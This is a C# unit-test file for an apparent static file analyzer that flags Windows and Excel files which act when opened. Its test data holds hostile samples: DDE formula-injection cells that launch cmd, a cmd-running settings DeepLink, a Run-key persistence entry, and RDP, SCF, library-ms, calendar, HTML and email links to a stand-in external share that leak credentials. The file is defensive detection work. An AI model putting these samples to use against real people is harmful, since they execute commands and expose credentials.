using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Text files that make Windows or Excel do something when they are opened.</summary>
public sealed class WindowsFileTests
{
    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Theory]
    [InlineData("a.rdp", "full address:s:desk.sign-in.cfd:3389\r\ndrivestoredirect:s:*\r\n", "Remote Desktop Connection", "NL-YARA-024")]
    [InlineData("a.rdp", "alternate full address:s:45.13.7.9\r\nredirectdrives:i:1\r\n", "Remote Desktop Connection", "NL-YARA-024")]
    [InlineData("a.reg", "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"a\"=\"C:\\\\Users\\\\a.exe\"\r\n", "Windows Registry File", "NL-YARA-025")]
    [InlineData("a.iqy", "WEB\r\n1\r\nhttps://files.sign-in.cfd/q\r\n", "Excel Query", "NL-YARA-016")]
    [InlineData("a.slk", "ID;P\r\nO;E\r\nC;X1;Y1;K0;EHALT()\r\nE\r\n", "Excel Text Document (SYLK)", "NL-YARA-014")]
    [InlineData("a.csv", "ID;P\r\nC;X1;Y1;K0;Ecmd|'/c calc'!A0\r\nE\r\n", "Excel Text Document (SYLK)", "NL-YARA-020")]
    [InlineData("a.csv", "name,sum\r\nAna,=cmd|'/c calc'!A0\r\n", "Plain Text", "NL-YARA-020")]
    [InlineData("a.csv", "name;sum\r\nAna;\"@SUM(1+9)*cmd|'/c calc'!A0\"\r\n", "Plain Text", "NL-YARA-020")]
    [InlineData("a.library-ms", "<libraryDescription><simpleLocation><url>\\\\files.sign-in.cfd\\share</url></simpleLocation></libraryDescription>", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.scf", "[Shell]\r\nIconFile=\\\\files.sign-in.cfd@SSL\\share\\a.ico\r\n", "Windows Settings File", "NL-YARA-022")]
    [InlineData("a.settingcontent-ms", "<PCSettings><DeepLink>%windir%\\system32\\cmd.exe /c calc.exe</DeepLink></PCSettings>", "Windows Settings File", "NL-YARA-023")]
    [InlineData("a.msc", "<MMC_ConsoleFile><String ID=\"1\">javascript:alert(1)</String></MMC_ConsoleFile>", "Windows Settings File", "NL-YARA-023")]
    [InlineData("a.ics", "BEGIN:VCALENDAR\r\nBEGIN:VALARM\r\nATTACH:file://files.sign-in.cfd/share/a.wav\r\nEND:VALARM\r\nEND:VCALENDAR\r\n", "Calendar Invitation", "NL-YARA-022")]
    [InlineData("a.html", "<html><a href='search-ms:query=a&crumb=location:x'>Open the invoice</a></html>", "HTML / Script Document", "NL-YARA-026")]
    [InlineData("a.html", "<html><img src='\\\\files.sign-in.cfd\\share\\a.png'></html>", "HTML / Script Document", "NL-YARA-022")]
    public void WhatAFileMakesWindowsDo_IsFound(string name, string content, string type, string rule)
    {
        // Windows writes some of them in UTF-16
        Assert.All([Encoding.ASCII, Encoding.Unicode], encoding =>
        {
            var result = Analyzer.Analyze(name, [.. encoding.GetPreamble(), .. encoding.GetBytes(content)]);
            Assert.Equal(type, result.DetectedFileType);
            Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
            Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
            Assert.NotEmpty(AttackTechniqueMapper.Map([], [result]));
        });
    }

    /// <summary>What another computer shows or a program does was not looked at, and a list of names was.</summary>
    [Theory]
    [InlineData("a.rdp", "full address:s:desk.contoso.com\r\ndrivestoredirect:s:\r\nredirectclipboard:i:1\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.rdp", "full address:s:10.1.2.3\r\ndrivestoredirect:s:*\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.rdp", "screen mode id:i:2\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.reg", "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\App]\r\n\"Color\"=dword:00000001\r\n", ThreatVerdict.Benign)]
    [InlineData("a.reg", "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"a\"=-\r\n", ThreatVerdict.Benign)]
    [InlineData("a.csv", "name,sum\r\nAna,-12|3\r\nBen,=SUM(A1:A2)\r\n", ThreatVerdict.Benign)]
    [InlineData("a.scf", "[Shell]\r\nIconFile=\\\\fileserver\\share\\a.ico\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.url", "[InternetShortcut]\r\nURL=file://fileserver.contoso.local/share/a.docx\r\n", ThreatVerdict.Unknown)]
    [InlineData("a.appinstaller", "<AppInstaller Uri='https://apps.contoso.com/a.appinstaller'/>", ThreatVerdict.Unknown)]
    [InlineData("a.reg", "a:3:{s:4:\"name\";s:12:\"pear.php.net\";}", ThreatVerdict.Benign)]
    [InlineData("a.theme", "[Theme]\r\nDisplayName=Garden\r\n", ThreatVerdict.Benign)]
    [InlineData("a.html", "<html><p>Our garden opens in March. Bring gloves, seeds and good shoes.</p><a href='file://fileserver/share/a.docx'>Plan</a></html>", ThreatVerdict.Benign)]
    [InlineData("a.txt", "Windows can open search-ms: and ms-msdt: links, and \\\\files.example.org\\share is a share.", ThreatVerdict.Benign)]
    public void OrdinaryFiles_AreNotSuspicious(string name, string content, ThreatVerdict verdict)
    {
        var result = Analyzer.Analyze(name, Encoding.ASCII.GetBytes(content));

        Assert.DoesNotContain(result.MatchedRules, r => r.Severity == "High");
        Assert.True(result.Verdict == verdict, $"{result.Verdict}: {string.Join(" | ", result.Findings)}");
    }

    [Theory]
    [InlineData(@"\\files.sign-in.cfd\share\a", true)]
    [InlineData(@"//files.sign-in.cfd/share/a", true)]
    [InlineData(@"file://files.sign-in.cfd/share/a", true)]
    [InlineData(@"file:///\\files.sign-in.cfd\share\a.rtf!x", true)]
    [InlineData(@"\\45.13.7.9\share", true)]
    [InlineData(@"\\fileserver@80\share", true)]
    [InlineData(@"\\2a01-4f8--1.ipv6-literal.net\share", true)]
    [InlineData(@"file://[2a01:4f8::1]/share/a", true)]
    [InlineData(@"file://[::ffff:192.168.1.5]/share/a", false)]
    [InlineData(@"file://[fe80::1]/share/a", false)]
    [InlineData(@"\\fileserver\share", false)]
    [InlineData(@"\\nas.local\share", false)]
    [InlineData(@"\\192.168.1.5\share", false)]
    [InlineData(@"\\172.20.1.5\share", false)]
    [InlineData(@"\\?\C:\Windows", false)]
    [InlineData(@"\\.\pipe\a", false)]
    [InlineData(@"C:\Windows\a.exe", false)]
    [InlineData(@"file:///C:/Windows/a.exe", false)]
    [InlineData(@"file:///C|/Windows/a.exe", false)]
    [InlineData(@"file://localhost/C:/a", false)]
    [InlineData(@"https://files.sign-in.cfd/a", false)]
    [InlineData("", false)]
    public void ShareOutsideTheOrganisation_IsTold(string address, bool isExternal) => Assert.Equal(isExternal, NetworkShare.IsExternal(address));

    /// <summary>Outlook opens such a link without the warning it shows for others (CVE-2024-21413).</summary>
    [Fact]
    public void LinkToAShareInAnEmail_IsFound()
    {
        static StaticArtifactAnalysisResult With(string address) => Analyzer.Analyze("a.eml", Encoding.ASCII.GetBytes(
            $"From: a@b.example\r\nTo: c@d.example\r\nSubject: Plan\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n<p>Hello Ana, the plan for the garden is ready. Please tell me what you think.</p><a href=\"{address}\">Plan</a>"));

        Assert.All([@"file:///\\files.sign-in.cfd\share\a.rtf!x", "&#102;ile://files.sign-in.cfd/share/a", @"\\files.sign-in.cfd\a"], address => Assert.Contains(With(address).MatchedRules, r => r.RuleId == "NL-MAIL-009"));
        Assert.Contains(With("search-ms:query=a&amp;crumb=location:x").MatchedRules, r => r.RuleId == "NL-YARA-026");
        Assert.All([@"\\fileserver\plans\a.docx", "https://contoso.com/plan"], address => Assert.Equal(ThreatVerdict.Benign, With(address).Verdict));
    }
}
